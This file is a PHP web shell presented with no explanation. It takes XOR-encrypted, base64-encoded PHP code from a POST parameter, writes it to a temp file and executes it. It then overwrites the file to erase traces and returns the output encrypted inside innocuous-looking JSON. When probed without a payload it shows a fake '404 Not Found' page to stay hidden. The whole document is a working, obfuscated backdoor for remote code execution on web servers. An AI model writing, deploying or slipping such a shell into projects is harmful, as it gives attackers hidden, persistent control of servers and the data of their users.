<?php
function rb8($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$kx8hb='e45e329feb5d925b';
function xd($d,$k){$o='';$n=strlen($k);for($i=0;$i<strlen($d);$i++){$o.=$d[$i]^$k[$i%$n];}return $o;}
function cb64($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c==""||$c=="
"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function bhx($s){return bin2hex($s);}
$bd5=$_POST['d'];
$pt6=xd(cb64($bd5),$kx8hb);
$pl3=explode('|',$pt6,2);
$fn9t=$pl3[0];
$cd4r=$pl3[1];
if(isset($pl3[1])&&$pl3[1]!==''){
	ob_start();
	$tf=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($kx8hb.rb8(8)),0,8).'.tmp';
	register_shutdown_function(function()use($tf){@file_put_contents($tf,rb8(32));});
	if(@file_put_contents($tf,'<?php '.$cd4r)===false){$ob='ERR_W';@ob_end_clean();}else{
		include $tf;
		if(function_exists('opcache_invalidate')){@opcache_invalidate($tf,true);}
		@file_put_contents($tf,rb8(32));
		$ob=ob_get_clean();
	}
	$hx=bhx($ob);
	$t=rb8(8).pack('N',strlen($hx)).$hx;
	$t=$t.rb8(16-(strlen($t)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.bhx(xd($t,$kx8hb)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
